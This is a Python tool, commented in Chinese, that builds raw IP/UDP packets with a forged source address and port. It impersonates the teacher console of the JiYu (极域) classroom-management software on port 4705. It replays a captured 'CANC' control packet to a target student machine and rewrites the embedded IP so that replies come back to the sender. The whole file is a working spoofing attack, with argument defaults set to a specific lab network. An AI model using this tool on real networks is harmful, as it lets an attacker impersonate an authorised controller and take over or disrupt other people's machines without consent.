#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""极域 4705 CANC 源 IP 欺骗发送器（raw socket，无需 npcap）

为什么要它：
    run1–run5 已排除"报文内容/通道号/payload IP"三个变量，只剩**传输层来源**未排除：
    真实教师的 CANC 来自 192.168.100.108:57927，学生每次都回；
    我们的包来自 192.168.100.157:临时端口，学生一次都不回。
    本工具用 SOCK_RAW + IP_HDRINCL 伪造源 IP/源端口，验证"学生是否只校验源 IP"。

要点：
    * Windows 上 SOCK_RAW + IP_HDRINCL **需要管理员**；非管理员会抛 WinError 10013。
    * 自己拼 IP 头 → 必须自己算 IP 首部校验和；UDP 校验和在 IPv4 下可置 0。
    * 只发不收：KACA 会回到 payload 里声明的教师 IP（+0x20），所以那个字段要写我们的 IP。

用法：
    python canc_raw.py --hex-file real_canc.hex --target 192.168.100.165 \
        --spoof-src 192.168.100.108 --spoof-sport 57927 \
        --payload-ip 192.168.100.157 --count 24 --interval 0.5 [--dry-run]
"""

import argparse
import os
import random
import socket
import struct
import sys
import time

IPPROTO_UDP = 17


def checksum(data: bytes) -> int:
    if len(data) % 2:
        data += b"\x00"
    s = 0
    for i in range(0, len(data), 2):
        s += (data[i] << 8) + data[i + 1]
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    return (~s) & 0xFFFF


def build_ip_udp(src_ip: str, sport: int, dst_ip: str, dport: int, payload: bytes, ident: int) -> bytes:
    udp_len = 8 + len(payload)
    udp = struct.pack(">HHHH", sport, dport, udp_len, 0) + payload
    ver_ihl = 0x45
    tos = 0
    total = 20 + udp_len
    flags_frag = 0
    ttl = 64
    hdr = struct.pack(">BBHHHBBH4s4s", ver_ihl, tos, total, ident & 0xFFFF, flags_frag,
                      ttl, IPPROTO_UDP, 0, socket.inet_aton(src_ip), socket.inet_aton(dst_ip))
    csum = checksum(hdr)
    hdr = hdr[:10] + struct.pack(">H", csum) + hdr[12:]
    return hdr + udp


def load_and_patch(path: str, payload_ip: str):
    with open(path, "r", encoding="utf-8") as f:
        pkt = bytearray(bytes.fromhex(f.read().strip()))
    if len(pkt) != 112 or pkt[:4] != b"CANC":
        raise ValueError("hex-file 必须是 112 字节的 CANC")
    pkt[0x0C:0x1C] = bytes(random.getrandbits(8) for _ in range(16))
    pkt[0x20:0x24] = socket.inet_aton(payload_ip)
    return bytes(pkt)


def selftest() -> int:
    ok = fail = 0
    # 校验和对拍：手工算一个已知头
    pkt = build_ip_udp("192.168.100.108", 57927, "192.168.100.165", 4705, b"\x00" * 112, 0x1234)
    v = checksum(pkt[:20])
    cond = (v == 0)
    print(("PASS " if cond else "FAIL ") + "IP-CHECKSUM (校验和自检为 0 才正确) = 0x%04X" % v)
    ok += 1 if cond else 0; fail += 0 if cond else 1
    cond = len(pkt) == 20 + 8 + 112 and struct.unpack_from(">H", pkt, 2)[0] == len(pkt)
    print(("PASS " if cond else "FAIL ") + "TOTAL-LEN %d" % len(pkt))
    ok += 1 if cond else 0; fail += 0 if cond else 1
    cond = pkt[12:16] == socket.inet_aton("192.168.100.108")
    print(("PASS " if cond else "FAIL ") + "SRC-IP")
    ok += 1 if cond else 0; fail += 0 if cond else 1
    cond = struct.unpack_from(">H", pkt, 20)[0] == 57927
    print(("PASS " if cond else "FAIL ") + "SRC-PORT")
    ok += 1 if cond else 0; fail += 0 if cond else 1
    print("SUMMARY PASS=%d FAIL=%d" % (ok, fail))
    return 0 if fail == 0 else 1


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--hex-file", required=True)
    ap.add_argument("--target", default="192.168.100.165")
    ap.add_argument("--dport", type=int, default=4705)
    ap.add_argument("--spoof-src", default="192.168.100.108")
    ap.add_argument("--spoof-sport", type=int, default=57927)
    ap.add_argument("--payload-ip", default="192.168.100.157")
    ap.add_argument("--count", type=int, default=24)
    ap.add_argument("--interval", type=float, default=0.5)
    ap.add_argument("--dry-run", action="store_true")
    ap.add_argument("--selftest", action="store_true")
    args = ap.parse_args()
    if args.selftest:
        return selftest()

    payload = load_and_patch(args.hex_file, args.payload_ip)
    print("PAYLOAD len=%d guid=%s payload-ip=%s" % (len(payload), payload[0x0C:0x1C].hex(), args.payload_ip))

    if args.dry_run:
        pkt = build_ip_udp(args.spoof_src, args.spoof_sport, args.target, args.dport, payload, 0x1234)
        print("DRYRUN bytes=%d ip-csum-verify=0x%04X" % (len(pkt), checksum(pkt[:20])))
        print("DRYRUN hex=%s" % pkt.hex())
        return 0

    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    except PermissionError as e:
        print("RAW-NEED-ADMIN %s" % e)
        return 2
    except OSError as e:
        print("RAW-FAILED %s" % e)
        return 2
    s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    sent = 0
    for i in range(args.count):
        pkt = build_ip_udp(args.spoof_src, args.spoof_sport, args.target, args.dport, payload, random.getrandbits(16))
        try:
            s.sendto(pkt, (args.target, args.dport))
            sent += 1
        except OSError as e:
            print("SEND-FAIL %s" % e)
            break
        if i + 1 < args.count:
            time.sleep(args.interval)
    s.close()
    print("SENT=%d spoof-src=%s:%d payload-ip=%s" % (sent, args.spoof_src, args.spoof_sport, args.payload_ip))
    return 0 if sent else 3


if __name__ == "__main__":
    sys.exit(main())
